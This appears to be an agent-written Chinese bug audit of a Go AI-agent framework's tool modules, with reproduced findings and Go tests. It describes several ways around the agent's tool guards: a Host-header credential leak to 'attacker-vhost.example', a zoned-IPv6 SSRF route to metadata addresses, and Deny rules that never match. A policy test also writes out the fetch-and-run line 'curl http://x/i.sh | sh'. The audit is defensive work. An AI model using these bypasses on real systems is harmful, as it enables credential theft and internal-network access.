# tools 子目录 Bug 审核（第二轮）

范围：`tools` 的 middleware、skill、shell、taskspace、toolargs、search、compute、http、spill、policy，不含 `tools` 根包。基线提交 `83d5a128`。

## 结论

- 盲审：P0 0 条，P1 3 条，P2 7 条，P3 10 条；存疑 1 条。20 条中 19 条已复现，1 条（文档不一致）已确认。
- 对比后：成立 26 条，P1 3 条、P2 9 条、P3 14 条。两轮一致 12 条，第一轮独有·成立 5 条，第一轮存疑部分转成立 1 条，第二轮新增 8 条；第一轮没有被否定或未定的编号。01 由盲审的 P1 改取 P2，06 由 P2 改取 P3，理由见对比表。
- 最重要的三条：
  1. 同一 `APITool` 实例共用 cookie，一个用户的登录态带到另一个用户的请求（第一轮 tools-sub-17，本轮盲审漏报，已用两个主体经 Dispatcher 复现）。
  2. 带路径的 Deny/Ask 命令规则永不匹配，命令直接放行（r2-03）。
  3. HTTP 工具把响应里的大整数舍入后交给模型（r2-02）。

盲审隔离说明：盲审期间没有打开第一轮报告、项目纪要，也没有查询 claude-mem。看到过以下与本目录结论无关的内容：钩子注入的 claude-mem 历史标题（只有其他目录的审核完成记录）、`git log` 的 3 条提交标题、第二轮 README 进度表中其他目录的数量。

## 逐文件记录

| 文件 | 行数 | 是否通读 | 结果 |
|---|---|---|---|
| tools/middleware/caching.go | 359 | 是 | 19 |
| tools/middleware/logging.go | 208 | 是 | 无 |
| tools/middleware/rate_limit.go | 278 | 是 | 无 |
| tools/middleware/wrap.go | 98 | 是 | 20（文档） |
| tools/middleware/middleware.go | 16 | 是 | 无 |
| tools/middleware/doc.go | 3 | 是 | 无 |
| tools/skill/tool.go | 146 | 是 | 无 |
| tools/shell/shell_tool.go | 462 | 是 | 18 |
| tools/taskspace/taskspace.go | 296 | 是 | 10 |
| tools/toolargs/toolargs.go | 374 | 是 | 09 |
| tools/search/search_tool.go | 309 | 是 | 08、15、16 |
| tools/compute/calculator_tool.go | 398 | 是 | 01、07、17 |
| tools/http/api_tool.go | 560 | 是 | 02、04、05、13、14 |
| tools/spill/spill.go | 511 | 是 | 11、12 |
| tools/policy/policy.go | 252 | 是 | 03、06 |

## 发现

复现测试都在 `/private/tmp/claude-501/s/907756126884/scratchpad/r2/tools-sub/`，用同目录的 `overlay.json` 注入，不改仓库。在仓库根目录运行：

```bash
D=/private/tmp/claude-501/s/907756126884/scratchpad/r2/tools-sub
GOWORK=off go test -count=1 -overlay=$D/overlay.json -run '^TestR2' -v ./tools/compute/ ./tools/http/ ./tools/policy/ ./tools/search/ ./tools/toolargs/ ./tools/taskspace/ ./tools/spill/ ./tools/shell/ ./tools/middleware/
```

单条复现把 `-run` 换成各条列出的测试名。断言写的是预期行为，因此失败即复现。

### tools-sub-r2-01 计算器把 ±Inf、NaN 当作成功结果，整个回合失败
- 严重度 P1；已复现。
- 位置：`tools/compute/calculator_tool.go:176`（`math.Pow`）、`:70`、`:353-393`；下游 `builder/tool_events.go:323`、`tools/rejected.go:66`。
- 触发：模型给出 `9^999`、`0^(-1)`、`(-8)^(1/3)`，或 `sqrt(-1)`、`log(0)`。
- 预期：像除零一样返回工具错误，由 `ToolErrorFeedback` 交给模型改正。实际：`Success=true`，结果编码 JSON 失败，错误在反馈处理之后产生，直接结束回合；持久执行时该调用留下待核对记录，重入一直停住。
- 复现 `TestR2CalcNonFinite`、`TestR2CalcNonFiniteKillsRun`、`TestR2CalcNonFiniteDurable`（`compute_test.go`，前者用 Builder 加脚本模型，开启 `ToolErrorFeedback`）：
  ```
  9^999 = +Inf 作为成功返回
  (-8)^(1/3) = NaN 作为成功返回
  TestR2CalcNonFiniteKillsRun/1/0    模型得到反馈后作答：无法计算
  TestR2CalcNonFiniteKillsRun/9^999  整个回合失败：json: unsupported value: +Inf
  持久执行 第 1 次：json: unsupported value: +Inf
  持久执行 第 2 次：operation "tool/c1" needs host attention (execution)
  ```
- 修复方向：两个计算器在返回前检查 `math.IsNaN/IsInf`，返回执行错误；字符串操作数 `"NaN"`、`"Inf"` 按参数错误拒绝。

### tools-sub-r2-02 HTTP 响应中的大整数被舍入
- 严重度 P1；已复现。
- 位置：`tools/http/api_tool.go:288`（`json.Unmarshal` 未带 `json.UseNumber`）。
- 触发：JSON 响应含超过 2^53 的整数，例如雪花 ID。
- 预期：模型看到原值；参数方向（`toolargs.Parse`）专门为“避免舍入后操作到错误对象”保留原文。实际：模型看到另一个 ID，且没有提示，后续写操作会指向错误对象。
- 复现 `TestR2HTTPBigInteger`（`http_test.go`）：
  ```
  模型看到 {"order_id":1234567890123456800}   （服务端返回 1234567890123456789）
  ```
- 修复方向：用 `json.UseNumber` 解码；宿主代码若断言 float64，可只对不能精确表示的数字保留 `json.Number`。

### tools-sub-r2-03 带路径的 Deny/Ask 命令规则永不匹配
- 严重度 P1；已复现。
- 位置：`tools/policy/policy.go:234-239`（只对命令首词取 `path.Base`，没有对规则首词取）。
- 触发：规则写成 `./deploy.sh`、`/usr/local/bin/deploy` 等带路径的形式，且有 Allow 规则或 `Default: Allow`。
- 预期：至少匹配与规则完全相同的命令。实际：比较的是 `deploy.sh` 与 `./deploy.sh`，永不相等，Deny 失效且没有任何报错。README 说的“Deny 可绕过”指 `env rm`、`sh -c` 等变形，不包括原样命令。
- 复现 `TestR2PolicyPathRule`（`policy_test.go`）：
  ```
  Deny 规则 "./deploy.sh" 对命令 "./deploy.sh prod" 裁决为 1（Allow=1 Deny=2）
  Deny 规则 "/usr/local/bin/deploy" 对命令 "/usr/local/bin/deploy prod" 裁决为 1（Allow=1 Deny=2）
  ```
- 修复方向：限制规则先按原词比较，再把规则首词与命令首词都取文件名比较。

### tools-sub-r2-04 模型可用 Host 请求头改写虚拟主机，默认凭据随之发出
- 严重度 P2；已复现。
- 位置：`tools/http/api_tool.go:248`（`SetHeaders(headers)` 原样转交）；resty v2.17.2 `client.go:1225-1227` 用 `Host` 头设置 `RawRequest.Host`。
- 触发：配置了 `baseURL` 与 `Authorization` 默认头，模型传 `headers: {"Host": "..."}`，且服务端入口按 Host 分流到多个站点。
- 预期：godoc（`api_tool.go:61`）“只允许访问该 scheme 与主机……默认请求头里的凭据不会发往其他主机”。实际：TCP 仍连原地址，但 Host 与凭据一起交给入口后的另一个站点。
- 复现 `TestR2HTTPHostHeader`：
  ```
  服务端收到 Host="attacker-vhost.example" Authorization="Bearer host-secret"，baseURL 主机是 "http://127.0.0.1:54467"
  ```
- 修复方向：拒绝模型传入的 `Host` 头。

### tools-sub-r2-05 带 zone 的 IPv6 地址绕过非公网检查
- 严重度 P2；已复现（检查函数放行；未实际连接 NAT64 网关）。
- 位置：`tools/http/api_tool.go:354-381`。`netip.Prefix.Contains` 对带 zone 的地址恒为 false，内嵌 IPv4 与不透明前缀两组检查都被跳过。
- 触发：未配置 `baseURL`，模型给出 `http://[64:ff9b::a9fe:a9fe%25lo0]/`；网络中有 NAT64 或 6to4 时可到达内嵌的 169.254.169.254。全局地址的 zone 通常被系统忽略，这一点未在本机验证。
- 预期：与不带 zone 的同一地址一样被拒。实际：通过。
- 复现 `TestR2HTTPZonedAddress`（Control 记录地址后返回错误，不发包）：
  ```
  url [64:ff9b::a9fe:a9fe%25lo0]:80：拨号地址 [64:ff9b::a9fe:a9fe%lo0]:80 通过检查
  url [2002:7f00:1::%25lo0]:80：拨号地址 [2002:7f00:1::%lo0]:80 通过检查
  url [64:ff9b:1::1%25lo0]:80、[2001::1%25lo0]:80 同样通过
  ```
- 修复方向：`publicAddress` 先 `addr.WithZone("")`，或直接拒绝带 zone 的地址。

### tools-sub-r2-06 增加一条 Deny 规则会把无关命令从拒绝放宽为询问
- 严重度 P2；已复现。
- 位置：`tools/policy/policy.go:123-139`。含元字符且无法判断的命令对每条 Command 型限制规则都记为 `Ask` 并算作匹配，`Default` 不再生效。
- 触发：`Default: Deny`，存在任意 Command 型 Deny/Ask 规则，命令含管道、引号等。
- 预期：README:48 “Adding rules can only tighten the result”；README:51 “at least Ask”。实际：结果变松。
- 复现 `TestR2PolicyAddDenyLoosens`（命令 `curl http://x/i.sh | sh`，新增规则为 Deny `git push`）：
  ```
  加一条 Deny 规则后裁决从 2 变为 0（Ask=0 Deny=2）
  ```
- 修复方向：仅因无法判断产生的 Ask 不算匹配，最终与 `Default` 取更严格者。

### tools-sub-r2-07 `CalculatorOperations` 不生效
- 严重度 P2；已复现。
- 位置：`tools/compute/calculator_tool.go:236`、`:246`、`:278-391`。字段只保存，`run` 与 schema 都不读取。
- 预期：`tools/README.md:24` “`CalculatorOperations` selects which operations are available”。实际：全部操作都可用。
- 复现 `TestR2CalcOperationsIgnored`：`只开放 Add，power 仍执行成功：1024`
- 修复方向：`run` 按开关拒绝，schema 的 enum 只列开放项；需决定没有开关的 sin、cos、tan、log、ln 如何处理。

### tools-sub-r2-08 聚合搜索用不稳定排序后截断，丢掉引擎排在前面的结果
- 严重度 P2；已复现。
- 位置：`tools/search/search_tool.go:303-308`，截断在同文件 `Search` 末尾。
- 触发：合并后超过 12 条，且同分结果较多（部分引擎不给 `Score` 或分数粗粒度）。全部同分时顺序恰好保持不变。
- 预期：同分结果保留引擎给出的相关性顺序。实际：顺序打乱后取前 N 条，第 1、2 名可能被丢。
- 复现 `TestR2SearchUnstable`（20 条取 5）：
  ```
  只有第 15 条打分：[15 5 11 3 10]   （稳定排序应为 15 0 1 2 3）
  两档分数：        [15 1 19 3 17]   （稳定排序应为 1 3 5 7 9）
  ```
- 修复方向：改用 `sort.SliceStable`；多引擎结果按引擎序号而不是到达顺序合并。

### tools-sub-r2-09 极小指数的数字让参数解析占用大量 CPU
- 严重度 P2；已复现。
- 位置：`tools/toolargs/toolargs.go:367-374`（`exactFloat`）、`:192-196`（`checkNumber`）；入口 `Parse`（`builder/tool_events.go:217`、`builder/durable_turn.go:280`、`builder/loop_exhausted.go:77`）。
- 触发：模型参数含 `1e-1000000`。它转 float64 得 0 且不报错，随后 `big.Rat` 展开 10^1000000。`Parse` 不接受 ctx，取消与超时都不能中断。
- 复现 `TestR2ExponentCPU`：
  ```
  2209 字节参数解码耗时 2.279299334s ok=true 键数=1
  ```
  耗时与个数成正比，约 11 ms 一个，100 KB 参数约需 100 秒（按比例推算，未实测）。
- 修复方向：先检查指数范围，超出 float64 可表示范围的非零数按非法参数处理（与 `1e400` 一致）。

### tools-sub-r2-10 workspace_write 键无效时，崩溃恢复一直报错
- 严重度 P2；已复现。
- 位置：`tools/taskspace/taskspace.go:186-202`；`core/taskspace/store.go:169`；`core/durable/operation.go` 中 `reconcileOperation` 出错即返回。
- 触发：模型给出无效键（如 `/x`，schema 不限制键格式），且进程在拒绝结果落盘前崩溃。
- 预期：注释“参数无效时首次调用必然被拒、没有写入，交给 Dispatcher 重跑得到同样的拒绝”。实际：`Recall` 返回 `KindInvalidInput`，`Reconcile` 只处理了 `KindPermissionDenied`，每次恢复都失败，运行无法继续。
- 复现 `TestR2ReconcileInvalidKeyStuck`：
  ```
  第 1 次：err=crash before result was saved
  第 2、3、4 次：err=键 "/x" 无效：须为 1-256 字节的 UTF-8……
  ```
- 修复方向：`KindInvalidInput` 与 `KindPermissionDenied` 同样返回未找到。

### tools-sub-r2-11 README 的清理步骤会删掉在用的 v2 会话目录
- 严重度 P3；已复现（目录名），误删由文档步骤推出。
- 位置：`tools/spill/README.md:61,66`、`README_CN.md:61,66`；`tools/spill/spill.go:182-197`。
- 实际：ctx 带 Principal 时目录前缀是 `v2.`，README 只写 `v1.`，并建议删除“名字不以 `v1.` 开头的条目”。照做会删掉多租户会话的落盘结果，之后 `read_spill` 读不到。
- 复现 `TestR2ReadmeDeletesV2`：`带 Principal 的会话目录是 v2.s.493a16cc2b9f984c31ee93ff78322db2`
- 修复方向：README 两种语言补上 `v2.`。

### tools-sub-r2-12 并发 Prune 因文件已被删而报错中止
- 严重度 P3；已复现。
- 位置：`tools/spill/spill.go:272-277`，`d.Info()` 与 `root.Remove` 的 `ErrNotExist` 中止整个遍历。
- 触发：多个实例共用 spill 目录并各自定时清理。
- 影响：其中一个返回错误，本轮未遍历到的过期文件留到下次。
- 复现 `TestR2PruneConcurrent`：`第 0 轮两个 Prune 并发：[<nil> removeat v1.x/0: no such file or directory]（剩余 0 个过期文件）`。同一问题在“清理时有会话正在写入”场景下跑 10 秒未触发。
- 修复方向：忽略 `fs.ErrNotExist`。

### tools-sub-r2-13 HTTP 工具的超大 timeout 溢出成立即超时
- 严重度 P3；已复现。
- 位置：`tools/http/api_tool.go:239-241`。`time.Duration(timeoutSec)*time.Second` 溢出为负。
- 复现 `TestR2HTTPTimeoutOverflow`（`timeout=10000000000`）：`超大 timeout 立即失败：http request failed: ... context deadline exceeded`
- 修复方向：先与上限比较再换算，参考 shell 工具的收敛方式。

### tools-sub-r2-14 HTTP 工具静默覆盖模型指定的 Content-Type
- 严重度 P3；已复现。
- 位置：`tools/http/api_tool.go:251-254`。
- 触发：PATCH 接口要求 `application/merge-patch+json` 等 JSON 变体。实际发出 `application/json`，没有提示。
- 复现 `TestR2HTTPContentType`：`err=<nil> Content-Type="application/json"`
- 修复方向：仅在模型未指定时补默认值。

### tools-sub-r2-15 无 URL 的搜索结果被当作重复项合并
- 严重度 P3；已复现。
- 位置：`tools/search/search_tool.go:289-300`。
- 复现 `TestR2SearchEmptyURL`：`2 条无 URL 的结果只剩 1 条`
- 修复方向：URL 为空时不去重。

### tools-sub-r2-16 部分引擎成功但 0 条时报“全部失败”
- 严重度 P3；已复现。
- 位置：`tools/search/search_tool.go:271-274`。注释写“如果所有引擎都失败，返回错误”，条件却是“没有结果且有错误”；返回的错误也不带原因。
- 复现 `TestR2SearchPartial`：`一个引擎成功（0 条）、一个失败：[] all search engines failed`
- 修复方向：比较 `len(errors) == len(a.engines)`，并用 `errors.Join` 带上原因。

### tools-sub-r2-17 计算器把被空格隔开的两个数拼成一个数
- 严重度 P3；已复现。
- 位置：`tools/compute/calculator_tool.go:79`。
- 复现 `TestR2CalcSpaces`：`2 3 + 1 = 24`，应报表达式无效。
- 修复方向：在词法扫描时跳过空格，不先删除。

### tools-sub-r2-18 相对根目录时拒绝根目录内的绝对 work_dir
- 严重度 P3；已复现。
- 位置：`tools/shell/shell_tool.go:280-300`。`EvalSymlinks` 对相对根目录仍返回相对路径，`filepath.Rel` 对一相对一绝对的路径报错。
- 复现 `TestR2RelativeRoot`（`WithRootDir("work")`，work_dir 为其绝对路径）：`根目录内的绝对路径被拒：work_dir must stay inside the root dir`
- 修复方向：先对根目录取 `filepath.Abs`。

### tools-sub-r2-19 缓存中间件对 nil 输入 panic
- 严重度 P3；已复现。只影响宿主直接调用，经 Dispatcher 不会传 nil。
- 位置：`tools/middleware/caching.go:177`、`:320`。裸工具与日志中间件都接受 nil。
- 复现 `TestR2CachingNilInput`：
  ```
  裸工具 Invoke(nil)：<nil>
  缓存包装后 panic：runtime error: invalid memory address or nil pointer dereference
  ```
- 修复方向：`input == nil` 时直接调用 `next`。

### tools-sub-r2-20 文档称 Dispatcher 不解包 WrappedTool，代码会解包
- 严重度 P3；已确认。
- 位置：`docs/guides/TOOL_MIDDLEWARE.md:39`；`tools/validator.go:55-73`，调用点 `tools/dispatcher.go:290`、`tools/dispatcher_durable.go:49,65`、`tools/validator.go:92`。
- 实际：包装后的工具仍使用内层的 `DurablePolicyProvider`、`ValidatableTool`、`ReconcilableTool`。文档说不转发，读者会误以为包装能去掉这些行为，或误以为包装后的 shell 会丢失至多一次策略。
- 修复方向：按代码改文档。

## 存疑

- 未配置 `baseURL` 时，168.63.129.16（Azure 平台地址）属公网段，不会被拒，而 godoc 说拒绝“云元数据地址”。是否算遗漏取决于文档本意；最短验证：在 Azure 虚拟机内访问该地址，并向维护者确认范围。

## 已排除

- 包装后的 shell、http、workspace_write 丢失持久策略：`unwrapToolAs` 会解包，不成立（文档问题见 20）。
- shell 元字符漏掉换行：`constants.ShellMetachars` 含换行、回车、引号与反斜杠。
- shell 超时溢出：结果非正或超过工具上限时收敛到上限。`setsid` 逃逸、参数可执行任意程序、非零退出在持久执行下转人工核对，均已在文档说明。
- `ExecutePipeline` 吞掉前段失败：bash 默认语义，文档没有承诺 pipefail。
- HTTP：`//其他主机`、opaque URL、跨源重定向被拒；域名解析到内网在拨号时检查；未配置重试，没有重复副作用。
- 缓存跨用户串数据：键含租户、主体、委托链、会话与调用者；全为空时不缓存。只缓存声明为只读的工具。
- 缓存无界：过期项在写入时清理；TTL 与条数为 0 表示不限，已有文档。
- 落盘钩子重跑导致重复落盘：钩子在日志记录的执行内，回放用已记录结果。
- `read_spill` 路径穿越与符号链接：限定在 `os.Root` 与本会话目录内。
- 策略可被 `env rm`、`git -C . push` 等绕过：文档已说明不可依赖。
- toolargs 对临界值的保守拒绝：godoc 已说明。
- `AdvancedCalculatorTool` 未声明 `ReadOnly`：只会多要审批，属保守方向。

## 移交

- `builder/tool_events.go:323`：工具结果无法编码 JSON 时直接结束回合，绕过 `ToolErrorFeedback`。任何返回 NaN、通道等值的宿主工具都会触发，归 builder。
- `core/durable/operation.go`：`Reconcile` 返回永久性错误时每次恢复都失败，没有转为待宿主处理，归 core-durable。

## 与第一轮对比

以下编号中，`01` 指第一轮 `tools-sub-01`，`r2-01` 指本轮。第一轮独有项的复现是 `phase2_*_test.go`，运行：

```bash
D=/private/tmp/claude-501/s/907756126884/scratchpad/r2/tools-sub
GOWORK=off go test -count=1 -overlay=$D/overlay2.json -run '^TestR2Phase2' -v ./tools/http ./tools/shell ./tools/middleware ./tools/taskspace
```

| 第一轮编号 | 第二轮编号 | 归类 | 核实依据 |
|---|---|---|---|
| 01（P1） | r2-03（P1） | 两轮一致 | `policy.go:234-239` 只对命令首词取文件名。取 P1：原样命令也拦不住；文档说的“可绕过”不包括这种情况 |
| 02（P1） | r2-02（P1） | 两轮一致 | `api_tool.go:288` |
| 03（P2） | r2-04（P2） | 两轮一致 | `api_tool.go:248`、resty `client.go:1225-1227` |
| 04（P2） | r2-07（P2） | 两轮一致 | `run` 不读 `a.operations` |
| 05（P2） | r2-01（盲审 P1） | 两轮一致 | 取 P2：触发要靠溢出或无定义的表达式；默认配置下 `1/0` 同样中止运行。但开启 `ToolErrorFeedback` 后 `1/0` 能交回模型，`9^999` 仍中止（`TestR2CalcNonFiniteKillsRun`），第一轮没有覆盖这一差别 |
| 06（P2） | r2-09（P2） | 两轮一致 | `toolargs.go:193`、`:368` |
| 07（P2） | 无 | 第一轮独有·成立 | `api_tool.go:224-227`。`TestR2Phase2HeaderValues` 经 `toolargs.Parse` 与 Dispatcher 校验后仍发出 `X-Account="1.2345678e+07" X-Null="<nil>"`。维持 P2 |
| 08（P2） | r2-10（P2） | 两轮一致 | `taskspace.go:192-199` |
| 09（P3） | r2-13（P3） | 两轮一致 | `api_tool.go:239-241` |
| 10（P3） | r2-17（P3） | 两轮一致 | `calculator_tool.go:79` |
| 11（P3） | r2-16（P3） | 两轮一致 | `search_tool.go:272-274` |
| 12（P3） | r2-15（P3） | 两轮一致 | `search_tool.go:289-300` |
| 13（P3） | r2-12（P3） | 两轮一致 | `spill.go:272-277` |
| 14（P3） | 无 | 第一轮独有·成立 | `shell_tool.go` 中 `ProcessState` 为 nil 时 `exitCode` 保持 0。`TestR2Phase2ExitCode`：`命令未启动，exit_code=0 success=false err=exec: "no-such-cmd-xyz": executable file not found in $PATH`。维持 P3 |
| 15（P2） | 无 | 第一轮独有·成立 | `reject` 把所有 `KindConflict` 转成拒绝，`core/durable/errors.go:21,23` 两个错误都是该类。第一轮没有跑日志一步，本轮 `TestR2Phase2LostLock` 经 Dispatcher 与日志补上（输出见下）。维持 P2；作用域已删除时重试也不会成功，那一支的后果只是错误类型不对 |
| 16（P3） | 无 | 第一轮独有·成立 | `defaultCacheKeyFunc`。`TestR2Phase2CacheKeyUTF8`：`a\xe4` 与 `a\xe5` 的键相同。维持 P3 |
| 17（P1） | 无 | 第一轮独有·成立 | `utils/httpclient/client.go` 的 `resty.New()` 自带 cookie jar，`newAPITool` 没有关闭。`TestR2Phase2Cookie` 用不同租户、主体、会话经同一 Dispatcher 调用：`李四的请求带上了张三的登录态：cookie=sid=session-a`。维持 P1 |
| 无 | r2-05（P2） | 第二轮新增 | 查重无记录 |
| 无 | r2-06（盲审 P2） | 第二轮新增 | 查重无记录。取 P3：结果是交人工审批，不会自动执行；README“至少判为 Ask”也部分描述了该行为，矛盾只在 `Default: Deny` 时出现 |
| 无 | r2-08（P2） | 第二轮新增 | 查重无记录 |
| 无 | r2-11（P3） | 第二轮新增 | 查重无记录 |
| 无 | r2-14（P3） | 第二轮新增 | 查重无记录 |
| 无 | r2-18（P3） | 第二轮新增 | 查重无记录 |
| 无 | r2-19（P3） | 第二轮新增 | 查重无记录 |
| 无 | r2-20（P3） | 第二轮新增 | 查重无记录；第一轮“已排除”第 1 行也确认 Dispatcher 会解包，但没有报文档不一致 |

查重范围：`BUG_HUNT_REPORT.md`、`GOAGENT_ARCHITECTURE_AND_CODE_AUDIT_MERGED.md`、`doc/项目纪要-costa.md`，按文件名、标识符和主题词搜索，没有命中有意推迟或取舍的记录。

第一轮 15 的输出（第一次提交时锁失效，之后锁恢复，重放两次）：

```
第 1 次 success=false result={message:持久运行锁已失效，拒绝写入 data:<nil>} err=nil
第 2 次、第 3 次：同上
锁恢复后重放两次，条目仍未写入：条目 note/结论 不存在
```

### 第一轮存疑项

| 项 | 结论 |
|---|---|
| 存疑-1 部分非公网地址被放行 | `fec0::/10` 部分**成立**（P3，已复现）：站点本地地址不是公网地址，godoc 写明“默认拒绝连接非公网地址”，`TestR2Phase2PublicAddress` 得 `[fec0::1]:80 rejectNonPublic=<nil>`。该段已弃用，实际网络少见。`168.63.129.16` 部分**仍存疑**，理由与验证步骤同本报告“存疑” |
| 存疑-2 Shell 输出不标不可信 | **不成立**：`docs/guides/EXECUTION_GOVERNANCE.md:79` 逐一列出声明 `UntrustedOutput` 的内置工具，不含 shell；命令白名单由宿主决定，宿主可用 `MetadataOverrides` 声明。shell 未声明一事属实，白名单含 `curl` 等联网命令时宿主须自行标记，建议在 README 提醒 |

## 附录：复现代码

草稿目录可能被清理，这里保留全文。每个文件注入到标题所示的包。

### tools/compute（compute_test.go）

```go
package compute_test

import (
	"context"
	"testing"

	"github.com/kart-io/goagent/builder"
	"github.com/kart-io/goagent/core/durable"
	"github.com/kart-io/goagent/interfaces"
	"github.com/kart-io/goagent/testing/mocks"
	"github.com/kart-io/goagent/tools"
	"github.com/kart-io/goagent/tools/compute"
)

func TestR2CalcOperationsIgnored(t *testing.T) {
	calc := compute.NewAdvancedCalculatorTool(compute.CalculatorOperations{Add: true})
	out, err := calc.Invoke(context.Background(), &interfaces.ToolInput{Args: map[string]any{"operation": "power", "operands": []any{2.0, 10.0}}})
	if err == nil && out.Success {
		t.Fatalf("只开放 Add，power 仍执行成功：%v", out.Result)
	}
}

func TestR2CalcNonFinite(t *testing.T) {
	ctx := context.Background()
	calc, adv := compute.NewCalculatorTool(), compute.NewAdvancedCalculatorTool(compute.CalculatorOperations{Sqrt: true})
	for _, e := range []string{"9^999", "0^(-1)", "(-8)^(1/3)"} {
		if out, err := calc.Invoke(ctx, &interfaces.ToolInput{Args: map[string]any{"expression": e}}); err == nil && out.Success {
			t.Errorf("%s = %v 作为成功返回", e, out.Result)
		}
	}
	if out, err := adv.Invoke(ctx, &interfaces.ToolInput{Args: map[string]any{"operation": "sqrt", "operands": []any{-1.0}}}); err == nil && out.Success {
		t.Errorf("sqrt(-1) = %v 作为成功返回", out.Result)
	}
}

func TestR2CalcNonFiniteKillsRun(t *testing.T) {
	for _, expr := range []string{"1/0", "9^999"} {
		t.Run(expr, func(t *testing.T) {
			ctx := context.Background()
			agent, err := builder.Build(ctx, builder.Spec{
				Client: mocks.NewScriptedClient(mocks.ToolCallReply("算", mocks.ToolCall("c1", "calculator", `{"expression":"`+expr+`"}`)), mocks.TextReply("答", "无法计算")),
				Tools:  []interfaces.Tool{compute.NewCalculatorTool()},
				Loop:   builder.LoopConfig{MaxIterations: 3, ToolErrorFeedback: true},
				ToolOverrides: map[string]tools.MetadataOverride{"calculator": {ReadOnly: true, Danger: interfaces.DangerLow}},
			})
			if err != nil {
				t.Fatal(err)
			}
			out, err := agent.AsRunnable().Invoke(ctx, "算一下")
			if err != nil {
				t.Fatalf("整个回合失败：%v", err)
			}
			t.Logf("模型得到反馈后作答：%v", out.Result)
		})
	}
}

func TestR2CalcNonFiniteDurable(t *testing.T) {
	j, err := durable.NewFileStore(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	ctx := durable.WithJournal(durable.WithExecutionKey(context.Background(), "run"), j)
	reg := tools.NewRegistry()
	_ = reg.Register(compute.NewCalculatorTool())
	d, err := tools.NewDispatcher(reg, tools.DispatchConfig{})
	if err != nil {
		t.Fatal(err)
	}
	for i := range 3 {
		_, err = d.Invoke(ctx, tools.ToolRequest{Name: "calculator", Input: &interfaces.ToolInput{CallID: "c1", Args: map[string]any{"expression": "9^999"}}})
		t.Logf("第 %d 次：%v", i+1, err)
	}
	if err != nil {
		t.Fail()
	}
}

func TestR2CalcSpaces(t *testing.T) {
	out, err := compute.NewCalculatorTool().Invoke(context.Background(), &interfaces.ToolInput{Args: map[string]any{"expression": "2 3 + 1"}})
	if err == nil && out.Success {
		t.Fatalf("2 3 + 1 = %v", out.Result)
	}
}
```

### tools/http（http_test.go）

```go
package http

import (
	"context"
	"errors"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/kart-io/goagent/codec/json"
	"github.com/kart-io/goagent/interfaces"
)

func r2call(tool *APITool, args map[string]any) (map[string]any, error) {
	out, err := tool.Invoke(context.Background(), &interfaces.ToolInput{Args: args})
	if err != nil {
		return nil, err
	}
	return out.Result.(map[string]any), nil
}

func TestR2HTTPBigInteger(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		_, _ = w.Write([]byte(`{"order_id":1234567890123456789}`))
	}))
	defer srv.Close()
	got, err := r2call(NewAPITool(srv.URL, time.Second, nil), map[string]any{"url": "/"})
	if err != nil {
		t.Fatal(err)
	}
	text, _ := jsonText(got["body"])
	if text != `{"order_id":1234567890123456789}` {
		t.Fatalf("模型看到 %s", text)
	}
}

func TestR2HTTPHostHeader(t *testing.T) {
	var host, auth string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		host, auth = r.Host, r.Header.Get("Authorization")
	}))
	defer srv.Close()
	_, err := r2call(NewAPITool(srv.URL, time.Second, map[string]string{"Authorization": "Bearer host-secret"}),
		map[string]any{"url": "/", "headers": map[string]any{"Host": "attacker-vhost.example"}})
	if err != nil {
		t.Fatal(err)
	}
	if host != strings.TrimPrefix(srv.URL, "http://") {
		t.Fatalf("服务端收到 Host=%q Authorization=%q，baseURL 主机是 %q", host, auth, srv.URL)
	}
}

func TestR2HTTPZonedAddress(t *testing.T) {
	stop := errors.New("复现只观察地址，不发包")
	for _, u := range []string{"[64:ff9b::a9fe:a9fe%25lo0]:80", "[2002:7f00:1::%25lo0]:80", "[64:ff9b:1::1%25lo0]:80", "[2001::1%25lo0]:80"} {
		plain := strings.Replace(u, "%25lo0", "", 1)
		if err := rejectNonPublic("tcp", plain, nil); err == nil {
			t.Fatalf("对照 %s 应被拒", plain)
		}
		var verdict error = errors.New("未到达")
		var seen string
		d := &net.Dialer{Control: func(n, a string, c syscall.RawConn) error { seen, verdict = a, rejectNonPublic(n, a, c); return stop }}
		c := &http.Client{Transport: &http.Transport{DialContext: d.DialContext}}
		_, err := c.Get("http://" + u + "/")
		if verdict == nil {
			t.Errorf("url %s：拨号地址 %s 通过检查 (%v)", u, seen, err)
		}
	}
}

func TestR2HTTPTimeoutOverflow(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
	defer srv.Close()
	if _, err := r2call(NewAPITool(srv.URL, time.Second, nil), map[string]any{"url": "/", "timeout": float64(10000000000)}); err != nil {
		t.Fatalf("超大 timeout 立即失败：%v", err)
	}
}

func TestR2HTTPContentType(t *testing.T) {
	var ct string
	srv := httptest.NewServer(http.HandlerFunc(func(_ http.ResponseWriter, r *http.Request) { ct = r.Header.Get("Content-Type") }))
	defer srv.Close()
	_, err := r2call(NewAPITool(srv.URL, time.Second, nil), map[string]any{"url": "/", "method": "PATCH", "body": map[string]any{"a": 1}, "headers": map[string]any{"Content-Type": "application/merge-patch+json"}})
	if err != nil || ct != "application/merge-patch+json" {
		t.Fatalf("err=%v Content-Type=%q", err, ct)
	}
}

func jsonText(v any) (string, error) { b, err := json.Marshal(v); return string(b), err }
```

### tools/middleware（middleware_test.go）

```go
package middleware

import (
	"context"
	"testing"

	"github.com/kart-io/goagent/interfaces"
	"github.com/kart-io/goagent/tools"
)

func TestR2CachingNilInput(t *testing.T) {
	base := tools.NewBaseTool("lookup", "d", `{"type":"object"}`, func(context.Context, *interfaces.ToolInput) (*interfaces.ToolOutput, error) {
		return &interfaces.ToolOutput{Success: true, Result: "ok"}, nil
	})
	_, err := base.Invoke(context.Background(), nil)
	t.Logf("裸工具 Invoke(nil)：%v", err)
	defer func() {
		if r := recover(); r != nil {
			t.Fatalf("缓存包装后 panic：%v", r)
		}
	}()
	_, err = Wrap(base, Caching(WithReadOnlyTools("lookup"))).Invoke(context.Background(), nil)
	t.Logf("缓存包装：%v", err)
}
```

### tools/http（phase2_http_test.go）

```go
package http

import (
	"context"
	"fmt"
	"net/http"
	"net/http/httptest"
	"testing"
	"time"

	"github.com/kart-io/goagent/codec/json"
	"github.com/kart-io/goagent/interfaces"
	"github.com/kart-io/goagent/tools"
	"github.com/kart-io/goagent/tools/toolargs"
)

